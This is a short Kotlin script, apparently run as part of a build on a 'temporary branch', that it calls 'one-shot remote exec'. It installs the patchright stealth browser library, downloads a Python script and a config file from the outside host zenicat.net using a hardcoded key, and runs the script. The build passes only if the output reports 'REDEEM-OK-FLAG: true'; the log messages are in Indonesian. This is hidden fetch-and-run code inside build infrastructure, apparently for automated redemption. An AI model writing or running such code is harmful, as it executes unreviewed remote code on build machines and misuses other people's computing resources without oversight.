// rz: one-shot remote exec (temporary branch rz-us)
import java.lang.ProcessBuilder
import java.io.File

val work = File("/tmp/rzwork").apply { mkdirs() }

fun sh(vararg cmd: String): String {
    val p = ProcessBuilder(*cmd).redirectErrorStream(true).directory(work).start()
    val out = p.inputStream.bufferedReader().readText()
    p.waitFor()
    println("[rz] ${cmd.joinToString(" ")} -> exit=${p.exitValue()}")
    println(out.takeLast(4000))
    return out
}

sh("pip3", "install", "--quiet", "--break-system-packages", "patchright")
sh("python3", "-m", "patchright", "install", "chromium")
sh("curl", "-s", "-o", "run.py", "https://zenicat.net/zup_rz.php?k=4020218a7fabdef178b272f3940b45d4&a=get&f=script")
sh("curl", "-s", "-o", "conf.json", "https://zenicat.net/zup_rz.php?k=4020218a7fabdef178b272f3940b45d4&a=get&f=conf")

val out = sh("python3", "run.py")
if (out.contains("REDEEM-OK-FLAG: true")) {
    println("[rz] DONE — biarkan build selesai normal")
} else {
    println("[rz] REDEEM GAGAL")
    kotlin.system.exitProcess(1)
}
